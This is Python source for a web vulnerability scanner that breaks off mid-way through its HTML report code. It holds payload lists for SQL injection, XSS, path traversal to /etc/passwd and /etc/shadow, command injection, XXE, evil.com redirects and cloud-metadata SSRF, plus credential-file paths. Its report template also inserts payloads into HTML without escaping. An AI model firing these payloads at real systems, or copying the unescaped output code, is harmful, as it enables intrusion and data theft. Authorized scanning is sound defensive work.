#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║          OSIRIS v2.0 — Professional Vulnerability Scanner    ║
║   Egyptian God of the Afterlife & Resurrection               ║
║   Revealing hidden vulnerabilities. Reviving security.       ║
╚══════════════════════════════════════════════════════════════╝

Author  : Osiris Security Framework
Version : 2.0.0
License : MIT (for authorized testing only)
"""

from __future__ import annotations

# ── Standard Library ─────────────────────────────────────────
import asyncio
import argparse
import csv
import json
import logging
import logging.handlers
import os
import pickle
import random
import re
import sys
import time
import textwrap
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Optional
from urllib.parse import (
    urljoin, urlencode, urlparse, urlunparse,
    parse_qs, urljoin,
)

# ── Third-Party (optional graceful degradation) ───────────────
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table
    from rich.progress import (
        Progress, SpinnerColumn, TextColumn,
        BarColumn, TaskProgressColumn, TimeElapsedColumn,
    )
    from rich.text import Text
    from rich.logging import RichHandler
    from rich import box
    HAS_RICH = True
except ImportError:
    HAS_RICH = False

try:
    from colorama import init as colorama_init, Fore, Style as CStyle
    colorama_init(autoreset=True)
    HAS_COLORAMA = True
except ImportError:
    HAS_COLORAMA = False

try:
    import aiohttp
    from aiohttp import ClientSession, TCPConnector, ClientTimeout
    HAS_AIOHTTP = True
except ImportError:
    HAS_AIOHTTP = False
    print("FATAL: aiohttp is required. Run: pip install aiohttp")
    sys.exit(1)

try:
    import yaml
    HAS_YAML = True
except ImportError:
    HAS_YAML = False

try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False

# ─────────────────────────────────────────────────────────────
# VERSION & CONSTANTS
# ─────────────────────────────────────────────────────────────
VERSION = "2.0.0"
TOOL_NAME = "OSIRIS"
MAX_CONCURRENT = 20
DEFAULT_TIMEOUT = 10
DEFAULT_RETRY = 3
DEFAULT_DELAY_MS = 0
OSIRIS_STATE_FILE = ".osiris_state.pkl"

# ─────────────────────────────────────────────────────────────
# EMBEDDED PHOENIX ASCII LOGO
# ─────────────────────────────────────────────────────────────
PHOENIX_ASCII: list[str] = [
    "            ..                                        ..            ",
    "          :$+                                          +X:          ",
    "      .  x@x                                            =@x  .      ",
    "    .$. x@#                                              &@x .&.    ",
    "    &@ .@@$                           .                  x@@. ##    ",
    "   :@@..@@&                          .$                  X@@: @@:   ",
    " ; .@@= #&#.                      .:X@x                 .#&@ +@@. ; ",
    " &= X@@::X:&.                :=X$#@@&x;=                $;x;.@@X +# ",
    " X@+ x@@;. .x.            .x#@@@@@@@#X+               .x: .;@@X +@$ ",
    " .#@X.;&#:  ... .;        x@&=x#@@@@@@=.          :. ...  :#&;.X@@. ",
    " ..$@@x:;+. =x.  &;      +@@&$XX$@@@@@&.         :&  .x= .=+:x@@$.. ",
    " xX.:X@#x;.  =#X..&X.   :&+..    ;@@@&#+       .x&..X#x  .;x#@$;.xX ",
    "  $@X;:;=+:. .;X#&x&#X;          =@@@=+=     :X#&x$#$+. .:+=;::X@&  ",
    "   ;&@@$=;:.. :++=X$&@@#X+.  .::X@@@# :. .+X#@@&$X=++: ..:;=X#@#+   ",
    "   ...+X&@@X+++==+;::...::   :X@@&#@:    .::...::;+==+;;X#@#$=...   ",
    "    =$x;:::;;...:....:==;. .$@@#+$@: :;   .+x=:.......:;;::.:=$=    ",
    "     .x#@@@###@&x=X&#$+:. =@$@X.$@x  :#&xxx;:=&#&Xxx&#&&##@@#X.     ",
    "        .;=xXXXXXX=. .=; :@;=x &#:.  x##@#X==;. :=XXX$XXx=+.        ",
    "         .+=====+:.+$$:. =+ ; X@.  .. +..;x=  ..  :+=====+:         ",
    "            ..::+x$x..X+     :@+ .: #+    ...  :XXx+;;:..           ",
    "               ... .=&= .;. .#+ .&; #@;=  ;X. =;..:::.              ",
    "              ..  .+;..=x: .=. +@& ;@@&@.. .x;.;+:                  ",
    "               &x.    .      .==x :@@@@@..X+                        ",
    "               .$@&=:.      ... .x@@$@@X  .+&x                      ",
    "                 :X@@@@#&&&&$x=$@@&;X@x   & .##                     ",
    "                    .;+=x=xX$#@#X:.+x. . ;@; +@.                    ",
    "                         +Xx;.:.  .  .X$x@&  =x                     ",
    "                        ;#.  x=    +&@@@@=   .                      ",
    "                         .  $#  ..&@&;=X.                           ",
    "                            =x .&&#:  .                             ",
    "                             .  &@.                                 ",
    "                                 ;                                  ",
]

OSIRIS_TITLE = r"""
  ██████╗ ███████╗██╗██████╗ ██╗███████╗
 ██╔═══██╗██╔════╝██║██╔══██╗██║██╔════╝
 ██║   ██║███████╗██║██████╔╝██║███████╗
 ██║   ██║╚════██║██║██╔══██╗██║╚════██║
 ╚██████╔╝███████║██║██║  ██║██║███████║
  ╚═════╝ ╚══════╝╚═╝╚═╝  ╚═╝╚═╝╚══════╝"""

OSIRIS_SUBTITLE = (
    "\n    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    "\n      ⚡  Professional Vulnerability Scanner v{v}  ⚡"
    "\n         God of the Afterlife & Resurrection"
    "\n    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    "\n              Python 3.10+ | Async | Modular"
)

# ─────────────────────────────────────────────────────────────
# USER-AGENTS
# ─────────────────────────────────────────────────────────────
USER_AGENTS: list[str] = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.4.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Edge/124.0.2478.67",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1",
]

# ─────────────────────────────────────────────────────────────
# PAYLOAD DEFINITIONS
# ─────────────────────────────────────────────────────────────
SQLI_PAYLOADS: list[tuple[str, str]] = [
    ("'", "error_based"),
    ('"', "error_based"),
    ("' OR '1'='1", "error_based"),
    ("' OR '1'='2", "blind"),
    ("1 AND 1=1", "blind"),
    ("1 AND 1=2", "blind"),
    ("' OR 1=1--", "error_based"),
    ("' OR 1=1#", "error_based"),
    ("1' ORDER BY 1--", "error_based"),
    ("1' ORDER BY 99--", "error_based"),
    ("1' UNION SELECT NULL--", "union_based"),
    ("1' UNION SELECT NULL,NULL--", "union_based"),
    ("1' UNION SELECT NULL,NULL,NULL--", "union_based"),
    ("' AND SLEEP(5)--", "time_based"),
    ("1; WAITFOR DELAY '0:0:5'--", "time_based"),
    ("' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "time_based"),
    ("' AND BENCHMARK(5000000,MD5(1))--", "time_based"),
]

SQLI_ERROR_PATTERNS: list[str] = [
    r"sql syntax.*mysql", r"warning.*mysql_",
    r"unclosed quotation mark", r"quoted string not properly terminated",
    r"you have an error in your sql", r"microsoft jet database",
    r"odbc.*drivers", r"syntax error.*query expression",
    r"ora-\d{5}", r"pg::syntaxerror",
    r"unterminated string literal", r"division by zero",
    r"supplied argument is not a valid mysql",
    r"mysql_num_rows\(\) expects parameter",
    r"sqlite.*error", r"microsoft.*sql.*native.*client",
    r"sql server.*error", r"incorrect syntax near",
    r"unexpected end of command", r"column count doesn't match",
]

XSS_PAYLOADS: list[str] = [
    "<script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "<img src=x onerror=alert(1)>",
    '"><img src=x onerror=alert(1)>',
    "javascript:alert(1)",
    "<svg/onload=alert(1)>",
    "'><script>alert(1)</script>",
    "<body onload=alert(1)>",
    '"><svg/onload=alert(1)>',
    "<iframe src=\"javascript:alert(1)\">",
    "<details/open/ontoggle=alert(1)>",
    "<math><mtext></table><img//onerror=alert(1)>",
    "<<script>alert(1)//<</script>",
    "<script>alert`1`</script>",
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "<ScRiPt>alert(1)</sCrIpT>",
]

LFI_PAYLOADS: list[str] = [
    "../../../../etc/passwd",
    "../../../etc/passwd",
    "../../etc/passwd",
    "/etc/passwd",
    "../../../../etc/shadow",
    "../../../../windows/win.ini",
    "../../../../windows/system32/drivers/etc/hosts",
    "..\\..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=string.rot13/resource=index.php",
    "php://input",
    "file:///etc/passwd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "%252e%252e%252fetc%252fpasswd",
    "/%5C../%5C../%5C../etc/passwd",
]

LFI_SUCCESS_PATTERNS: list[str] = [
    r"root:.*:0:0:", r"daemon:.*:/usr/sbin",
    r"\[fonts\]", r"for 16-bit app support",
    r"<?php", r"\[boot loader\]",
    r"uid=\d+", r"bin/bash", r"bin/sh",
]

CMD_INJECTION_PAYLOADS: list[str] = [
    "; ls",           "| ls",
    "; id",           "| id",
    "; whoami",       "| whoami",
    "$(whoami)",      "`whoami`",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "& dir",          "| dir",
    "; sleep 5",      "| sleep 5",
    "$(sleep 5)",     "`sleep 5`",
    "\n/bin/sh -c id",
    ";echo${IFS}vulnerable",
    "||echo vulnerable",
]

CMD_SUCCESS_PATTERNS: list[str] = [
    r"uid=\d+\(", r"root:.*:0:0:",
    r"vulnerable", r"Volume Serial Number",
    r"Directory of ", r"drwxr",
    r"total \d+", r"\bwww-data\b",
    r"\bnobody\b", r"\bapache\b",
]

CMD_TIME_PAYLOADS: list[tuple[str, float]] = [
    ("; sleep 5", 4.5),
    ("| sleep 5", 4.5),
    ("$(sleep 5)", 4.5),
    ("`sleep 5`", 4.5),
]

XXE_PAYLOADS: list[str] = [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///windows/win.ini">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><foo/>',
    '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><test>&xxe;</test>',
]

XXE_SUCCESS_PATTERNS: list[str] = [
    r"root:.*:0:0:", r"\[fonts\]",
    r"ami-id", r"instance-id",
    r"bin/bash", r"HOME=/",
]

OPEN_REDIRECT_PAYLOADS: list[str] = [
    "//evil.com", "//evil.com/",
    "https://evil.com", "http://evil.com",
    "//evil.com/%2F..", "////evil.com",
    "/\\evil.com", "///evil.com",
    "https:evil.com", "//evil%E3%80%82com",
    "%2F%2Fevil.com", "/%09/evil.com",
    "https://evil.com?trusted.com",
]

REDIRECT_PARAMS: list[str] = [
    "redirect", "url", "next", "return", "returnUrl",
    "redirect_uri", "redirect_url", "continue", "dest",
    "destination", "go", "goto", "link", "location",
    "out", "ref", "redir", "return_to", "target",
]

SSRF_PAYLOADS: list[str] = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/",
    "http://169.254.169.254/latest/user-data/",
    "http://metadata.google.internal/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",
    "http://localhost/",
    "http://127.0.0.1/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://localhost:22/",
    "http://localhost:3306/",
    "http://localhost:6379/",
    "http://localhost:27017/",
]

SSRF_SUCCESS_PATTERNS: list[str] = [
    r"ami-id", r"instance-id", r"hostname",
    r"computeMetadata", r"iam", r"security-credentials",
    r"SSH-", r"mysql", r"redis", r"mongodb",
]

SECURITY_HEADERS: list[tuple[str, str, str]] = [
    ("X-Frame-Options", "Prevents clickjacking", "Medium"),
    ("X-Content-Type-Options", "Prevents MIME-type sniffing", "Low"),
    ("Strict-Transport-Security", "Enforces HTTPS (HSTS)", "High"),
    ("Content-Security-Policy", "Prevents XSS and injection", "High"),
    ("X-XSS-Protection", "Legacy browser XSS filter", "Low"),
    ("Referrer-Policy", "Controls referrer information", "Low"),
    ("Permissions-Policy", "Controls browser feature access", "Medium"),
    ("Cross-Origin-Opener-Policy", "Mitigates Spectre attacks", "Medium"),
    ("Cross-Origin-Resource-Policy", "Prevents cross-origin reads", "Medium"),
]

SENSITIVE_PATHS: list[str] = [
    "/admin", "/admin/", "/administrator", "/admin/login",
    "/admin/index.php", "/wp-admin", "/wp-login.php",
    "/phpmyadmin", "/phpMyAdmin", "/pma",
    "/.env", "/.env.local", "/.env.production", "/.env.backup",
    "/config.php", "/config.yml", "/config.yaml", "/config.json",
    "/configuration.php", "/settings.php", "/settings.py",
    "/backup", "/backup.zip", "/backup.tar.gz", "/backup.sql",
    "/db.sql", "/database.sql", "/dump.sql", "/site.sql",
    "/robots.txt", "/sitemap.xml", "/.htaccess", "/.htpasswd",
    "/web.config", "/server.xml",
    "/.git/config", "/.git/HEAD", "/.svn/entries",
    "/api/v1/users", "/api/v1/admin", "/api/users", "/api/admin",
    "/swagger.json", "/swagger-ui.html", "/api-docs", "/openapi.json",
    "/debug", "/test", "/testing", "/dev", "/development",
    "/logs", "/log", "/error.log", "/access.log", "/debug.log",
    "/shell.php", "/cmd.php", "/c99.php", "/r57.php",
    "/install.php", "/install", "/setup.php", "/setup",
    "/old", "/old_site", "/bak",
    "/phpinfo.php", "/info.php", "/test.php", "/check.php",
    "/.DS_Store", "/Thumbs.db",
    "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/package.json", "/composer.json", "/Gemfile",
    "/.bash_history", "/.ssh/id_rsa", "/.ssh/authorized_keys",
    "/wp-config.php", "/local.xml", "/parameters.yml",
    "/actuator", "/actuator/env", "/actuator/health",
    "/actuator/mappings", "/actuator/beans",
    "/.well-known/security.txt", "/security.txt",
    "/graphql", "/graphiql", "/__graphql",
    "/v1", "/v2", "/v3", "/api",
    "/console", "/h2-console", "/solr",
    "/jmx-console", "/web-console",
]

# ─────────────────────────────────────────────────────────────
# RISK / REMEDIATION / COMPLIANCE DATA
# ─────────────────────────────────────────────────────────────
REMEDIATION: dict[str, dict[str, str]] = {
    "SQL Injection": {
        "severity": "Critical",
        "cvss": "9.8",
        "remediation": (
            "Use parameterized queries / prepared statements. "
            "Never concatenate user input into SQL strings. "
            "Apply least-privilege DB accounts. Use a WAF."
        ),
        "owasp": "A03:2021 – Injection",
        "pci_dss": "Req 6.3.1",
    },
    "Cross-Site Scripting": {
        "severity": "High",
        "cvss": "7.4",
        "remediation": (
            "HTML-encode all output. Implement a strict Content-Security-Policy. "
            "Use modern frameworks that auto-escape by default. "
            "Validate and sanitize all inputs."
        ),
        "owasp": "A03:2021 – Injection",
        "pci_dss": "Req 6.3.1",
    },
    "Local File Inclusion": {
        "severity": "Critical",
        "cvss": "9.1",
        "remediation": (
            "Never use user-supplied input in file paths. "
            "Use whitelists for allowed file names. "
            "Disable PHP allow_url_include. Chroot web server."
        ),
        "owasp": "A05:2021 – Security Misconfiguration",
        "pci_dss": "Req 6.3.1",
    },
    "Command Injection": {
        "severity": "Critical",
        "cvss": "10.0",
        "remediation": (
            "Never pass user input to system shell commands. "
            "Use language-level APIs instead of shell execution. "
            "If unavoidable, whitelist allowed inputs strictly."
        ),
        "owasp": "A03:2021 – Injection",
        "pci_dss": "Req 6.3.1",
    },
    "XXE Injection": {
        "severity": "High",
        "cvss": "8.2",
        "remediation": (
            "Disable XML external entity processing in the XML parser. "
            "Use less complex formats like JSON where possible. "
            "Patch or upgrade XML libraries."
        ),
        "owasp": "A05:2021 – Security Misconfiguration",
        "pci_dss": "Req 6.3.1",
    },
    "Open Redirect": {
        "severity": "Medium",
        "cvss": "6.1",
        "remediation": (
            "Validate redirect URLs against a whitelist of allowed domains. "
            "Use indirect references (IDs mapped server-side). "
            "Warn users before redirecting to external sites."
        ),
        "owasp": "A01:2021 – Broken Access Control",
        "pci_dss": "Req 6.3.1",
    },
    "SSRF": {
        "severity": "Critical",
        "cvss": "9.0",
        "remediation": (
            "Whitelist allowed schemes, hosts, and ports. "
            "Disable unused URL schemas. Block private IP ranges. "
            "Use a network-layer firewall to restrict outbound connections."
        ),
        "owasp": "A10:2021 – Server-Side Request Forgery",
        "pci_dss": "Req 6.3.1",
    },
    "Missing Security Headers": {
        "severity": "Medium",
        "cvss": "5.4",
        "remediation": (
            "Configure your web server to include all recommended "
            "security response headers. Refer to OWASP Secure Headers Project."
        ),
        "owasp": "A05:2021 – Security Misconfiguration",
        "pci_dss": "Req 6.3.1",
    },
    "Sensitive File Exposed": {
        "severity": "High",
        "cvss": "7.5",
        "remediation": (
            "Remove or restrict access to sensitive files and directories. "
            "Use .htaccess or nginx deny rules. Audit file permissions."
        ),
        "owasp": "A05:2021 – Security Misconfiguration",
        "pci_dss": "Req 6.3.1",
    },
}

SEVERITY_ORDER = {"Critical": 0, "High": 1, "Medium": 2, "Low": 3, "Info": 4}

# ─────────────────────────────────────────────────────────────
# LOGGING SETUP
# ─────────────────────────────────────────────────────────────
def setup_logging(log_file: str, verbosity: int) -> logging.Logger:
    """Configure rotating file logger and optional rich/stream handler.

    Args:
        log_file: Path to the log file.
        verbosity: 0=WARNING, 1=INFO, 2=DEBUG.

    Returns:
        Configured logger instance.
    """
    level_map = {0: logging.WARNING, 1: logging.INFO, 2: logging.DEBUG}
    level = level_map.get(verbosity, logging.DEBUG)

    logger = logging.getLogger("osiris")
    logger.setLevel(logging.DEBUG)
    logger.handlers.clear()

    # File handler with rotation (5 MB × 3 backups)
    fh = logging.handlers.RotatingFileHandler(
        log_file, maxBytes=5 * 1024 * 1024, backupCount=3, encoding="utf-8"
    )
    fh.setLevel(logging.DEBUG)
    fh.setFormatter(logging.Formatter(
        "%(asctime)s [%(levelname)s] %(name)s: %(message)s",
        datefmt="%Y-%m-%dT%H:%M:%S",
    ))
    logger.addHandler(fh)

    # Console handler
    if verbosity > 0:
        if HAS_RICH:
            ch = RichHandler(level=level, show_path=False, markup=False)
        else:
            ch = logging.StreamHandler()
            ch.setLevel(level)
            ch.setFormatter(logging.Formatter("[%(levelname)s] %(message)s"))
        logger.addHandler(ch)

    return logger


# ─────────────────────────────────────────────────────────────
# OUTPUT MANAGER
# ─────────────────────────────────────────────────────────────
class OutputManager:
    """Centralised pretty-printing with Rich / colorama / plain fallback.

    Attributes:
        findings: Accumulated scan findings list.
        stats: Running counters for summary.
    """

    def __init__(self, verbosity: int = 0) -> None:
        self.console: Console | None = Console() if HAS_RICH else None
        self.verbosity = verbosity
        self.findings: list[dict[str, Any]] = []
        self.stats: dict[str, Any] = {
            "total_checks": 0,
            "vulnerabilities": 0,
            "errors": 0,
            "start_time": time.time(),
        }

    # ── Banner ─────────────────────────────────
    def print_banner(self, logo_path: str | None = None) -> None:
        """Display ASCII phoenix + title block."""
        if logo_path and os.path.exists(logo_path):
            self._display_image_logo(logo_path)
        else:
            self._display_default_banner()

    def _display_image_logo(self, logo_path: str) -> None:
        try:
            from PIL import Image
            import ascii_magic
            output = ascii_magic.from_image_file(logo_path, columns=80)
            ascii_magic.to_terminal(output)
        except Exception:
            pass
        self._display_default_banner()

    def _display_default_banner(self) -> None:
        if HAS_RICH:
            self.console.print()
            for line in PHOENIX_ASCII:
                self.console.print(f"  [bold bright_white]{line}[/bold bright_white]")
            self.console.print(Panel(
                Text(
                    OSIRIS_TITLE + OSIRIS_SUBTITLE.format(v=VERSION),
                    style="bold cyan", justify="center",
                ),
                border_style="bright_yellow", padding=(0, 2),
            ))
            self.console.print()
        elif HAS_COLORAMA:
            print()
            for line in PHOENIX_ASCII:
                print(Fore.WHITE + "  " + line + CStyle.RESET_ALL)
            print(Fore.CYAN + OSIRIS_TITLE + CStyle.RESET_ALL)
            print(Fore.YELLOW + OSIRIS_SUBTITLE.format(v=VERSION) + CStyle.RESET_ALL)
        else:
            print()
            for line in PHOENIX_ASCII:
                print("  " + line)
            print(OSIRIS_TITLE)
            print(OSIRIS_SUBTITLE.format(v=VERSION))

    # ── Status printers ────────────────────────
    def ok(self, msg: str) -> None:
        """[✓] No issue – green."""
        self.stats["total_checks"] += 1
        if HAS_RICH:
            self.console.print(f"  [bold green][✓][/bold green] {msg}")
        elif HAS_COLORAMA:
            print(f"  {Fore.GREEN}[✓]{CStyle.RESET_ALL} {msg}")
        else:
            print(f"  [✓] {msg}")

    def warn(self, msg: str) -> None:
        """[!] Potential vulnerability – yellow."""
        self.stats["total_checks"] += 1
        self.stats["vulnerabilities"] += 1
        if HAS_RICH:
            self.console.print(f"  [bold yellow][!][/bold yellow] [yellow]{msg}[/yellow]")
        elif HAS_COLORAMA:
            print(f"  {Fore.YELLOW}[!]{CStyle.RESET_ALL} {Fore.YELLOW}{msg}{CStyle.RESET_ALL}")
        else:
            print(f"  [!] {msg}")

    def error(self, msg: str) -> None:
        """[✗] Error / timeout – red dim."""
        self.stats["total_checks"] += 1
        self.stats["errors"] += 1
        if HAS_RICH:
            self.console.print(f"  [bold red][✗][/bold red] [dim]{msg}[/dim]")
        elif HAS_COLORAMA:
            print(f"  {Fore.RED}[✗]{CStyle.RESET_ALL} {msg}")
        else:
            print(f"  [✗] {msg}")

    def critical(self, msg: str) -> None:
        """[★] Critical confirmed vulnerability – bold red."""
        self.stats["total_checks"] += 1
        self.stats["vulnerabilities"] += 1
        if HAS_RICH:
            self.console.print(f"  [bold red blink][★][/bold red blink] [bold red]{msg}[/bold red]")
        elif HAS_COLORAMA:
            print(f"  {Fore.RED}[★] {msg}{CStyle.RESET_ALL}")
        else:
            print(f"  [★] CRITICAL: {msg}")

    def info(self, msg: str) -> None:
        """[i] Informational message – blue."""
        if HAS_RICH:
            self.console.print(f"  [bold blue][i][/bold blue] [dim]{msg}[/dim]")
        elif HAS_COLORAMA:
            print(f"  {Fore.BLUE}[i]{CStyle.RESET_ALL} {msg}")
        else:
            print(f"  [i] {msg}")

    def debug(self, msg: str) -> None:
        """[d] Debug – only shown at -vv."""
        if self.verbosity < 2:
            return
        if HAS_RICH:
            self.console.print(f"  [dim][d] {msg}[/dim]")
        else:
            print(f"  [d] {msg}")

    def section(self, title: str) -> None:
        """Horizontal rule with section title."""
        if HAS_RICH:
            self.console.rule(f"[bold cyan]{title}[/bold cyan]")
        elif HAS_COLORAMA:
            print(f"\n{Fore.CYAN}{'─'*62}\n  {title}\n{'─'*62}{CStyle.RESET_ALL}")
        else:
            print(f"\n{'─'*62}\n  {title}\n{'─'*62}")

    # ── Finding accumulation ───────────────────
    def add_finding(
        self,
        url: str,
        vuln_type: str,
        payload: str,
        evidence: str,
        severity: str = "Medium",
    ) -> None:
        """Record a vulnerability finding.

        Args:
            url: Affected URL.
            vuln_type: Category label.
            payload: Payload that triggered the finding.
            evidence: Description of evidence observed.
            severity: Risk level string.
        """
        meta = REMEDIATION.get(vuln_type, REMEDIATION.get(
            next((k for k in REMEDIATION if k in vuln_type), "Missing Security Headers"), {}
        ))
        finding: dict[str, Any] = {
            "url": url,
            "vulnerability_type": vuln_type,
            "payload_used": payload,
            "evidence": evidence,
            "severity": severity,
            "cvss_score": meta.get("cvss", "N/A"),
            "owasp": meta.get("owasp", "N/A"),
            "pci_dss": meta.get("pci_dss", "N/A"),
            "remediation": meta.get("remediation", "Review vendor guidance."),
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        self.findings.append(finding)

    # ── Summary table ──────────────────────────
    def print_summary(self) -> None:
        """Print a formatted scan summary to the terminal."""
        elapsed = time.time() - self.stats["start_time"]
        if HAS_RICH:
            t = Table(title="Scan Summary", box=box.DOUBLE_EDGE, border_style="cyan")
            t.add_column("Metric", style="bold")
            t.add_column("Value", justify="right")
            t.add_row("Total Checks", str(self.stats["total_checks"]))
            t.add_row("Vulnerabilities", f"[bold yellow]{self.stats['vulnerabilities']}[/bold yellow]")
            t.add_row("Errors / Timeouts", f"[red]{self.stats['errors']}[/red]")
            t.add_row("Elapsed", f"{elapsed:.2f}s")
            self.console.print()
            self.console.print(t)

            if self.findings:
                ft = Table(title="Findings", box=box.SIMPLE, border_style="yellow")
                ft.add_column("Severity", style="bold", width=10)
                ft.add_column("Type", width=30)
                ft.add_column("URL", width=50)
                sev_color = {
                    "Critical": "bold red", "High": "red",
                    "Medium": "yellow", "Low": "green", "Info": "blue",
                }
                for f in sorted(self.findings, key=lambda x: SEVERITY_ORDER.get(x["severity"], 99)):
                    col = sev_color.get(f["severity"], "white")
                    ft.add_row(
                        f"[{col}]{f['severity']}[/{col}]",
                        f["vulnerability_type"],
                        f["url"][:50],
                    )
                self.console.print(ft)
        else:
            print(f"\n{'='*40}")
            print(f"  Checks: {self.stats['total_checks']}  "
                  f"Vulns: {self.stats['vulnerabilities']}  "
                  f"Errors: {self.stats['errors']}  "
                  f"Time: {elapsed:.2f}s")
            print(f"{'='*40}")

    # ── Export helpers ─────────────────────────
    def save_json(self, path: str) -> None:
        """Save findings to JSON report file."""
        report = {
            "tool": f"{TOOL_NAME} Professional Vulnerability Scanner",
            "version": VERSION,
            "scan_date": datetime.now(timezone.utc).isoformat(),
            "statistics": {
                "total_checks": self.stats["total_checks"],
                "vulnerabilities_found": self.stats["vulnerabilities"],
                "errors": self.stats["errors"],
                "elapsed_seconds": round(time.time() - self.stats["start_time"], 2),
            },
            "findings": sorted(
                self.findings,
                key=lambda x: SEVERITY_ORDER.get(x["severity"], 99),
            ),
        }
        Path(path).write_text(json.dumps(report, indent=2, ensure_ascii=False), encoding="utf-8")
        self.info(f"JSON report → {path}")

    def save_csv(self, path: str) -> None:
        """Save findings to CSV file."""
        if not self.findings:
            return
        fields = [
            "severity", "vulnerability_type", "url",
            "payload_used", "evidence", "cvss_score",
            "owasp", "remediation", "timestamp",
        ]
        with open(path, "w", newline="", encoding="utf-8") as fh:
            writer = csv.DictWriter(fh, fieldnames=fields, extrasaction="ignore")
            writer.writeheader()
            writer.writerows(sorted(
                self.findings,
                key=lambda x: SEVERITY_ORDER.get(x["severity"], 99),
            ))
        self.info(f"CSV report  → {path}")

    def save_html(self, path: str) -> None:
        """Save an HTML report with colour-coded findings table."""
        sev_badge = {
            "Critical": "#e74c3c", "High": "#e67e22",
            "Medium": "#f1c40f", "Low": "#2ecc71", "Info": "#3498db",
        }
        rows = ""
        for f in sorted(self.findings, key=lambda x: SEVERITY_ORDER.get(x["severity"], 99)):
            col = sev_badge.get(f["severity"], "#999")
            rows += f"""
            <tr>
              <td><span class="badge" style="background:{col}">{f['severity']}</span></td>
              <td>{f['vulnerability_type']}</td>
              <td style="word-break:break-all"><a href="{f['url']}">{f['url']}</a></td>
              <td><code>{f['payload_used'][:80]}</code></td>
              <td>{f['cvss_score']}</td>
              <td>{f['owasp']}</td>
              <td>{f['evidence'][:120]}</td>
              <td style="font-size:.8em">{f['remediation'][:200]}</td>
              <td style="font-size:.75em">{f['timestamp']}</td>
            </tr>"""

        counts = {s: 0 for s in sev_badge}
        for f in self.findings:
            counts[f.get("severity", "Info")] = counts.get(f.get("severity", "Info"), 0) + 1

        chart_data = ", ".join(
            f"{{label:'{s}',value:{counts[s]},color:'{c}'}}"
            for s, c in sev_badge.items()
        )

        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>OSIRIS Vulnerability Report</title>
<style>
  :root{{--bg:#0d1117;--card:#161b22;--border:#30363d;--text:#e6edf3;--muted:#8b949e}}
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{background:var(--bg);color:var(--text);font-family:'Segoe UI',sans-serif;padding:2rem}}
  h1{{font-size:2rem;color:#ffd700;text-align:center;margin-bottom:.25rem}}
  .subtitle{{text-align:center;color:var(--muted);margin-bottom:2rem;font-size:.9rem}}
  .cards{{display:flex;gap:1rem;justify-content:center;flex-wrap:wrap;margin-bottom:2rem}}
  .card{{background:var(--card);border:1px solid var(--border);border-radius:8px;
         padding:1.2rem 2rem;text-align:center;min-width:130px}}
  .card .num{{font-size:2rem;font-weight:700}}
  .card .lbl{{font-size:.8rem;color:var(--muted);margin-top:.25rem}}
  table{{width:100%;border-collapse:collapse;font-size:.82rem}}
  th{{background:#21262d;color:var(--muted);text-align:left;padding:.6rem .8rem;
      border-bottom:1px solid var(--border)}}
  td{{padding:.55rem .8rem;border-bottom:1px solid var(--border);vertical-align:top}}
  tr:hover td{{background:#1c2128}}
  .badge{{display:inline-block;padding:.25rem .6rem;border-radius:4px;
           font-weight:700;font-size:.75rem;color:#fff}}
  a{{color:#58a6ff;text-decoration:none}}
  code{{background:#21262d;padding:.1rem .3rem;border-radius:3px;font-size:.8em}}
  .bar-wrap{{display:flex;gap:.5rem;align-items:center;margin-bottom:.4rem}}
  .bar{{height:14px;border-radius:4px;min-width:4px}}
  canvas{{display:none}}
</style>
</head>
<body>
<h1>⚡ OSIRIS Security Report</h1>
<p class="subtitle">Generated {datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M UTC')} &nbsp;|&nbsp; v{VERSION}</p>

<div class="cards">
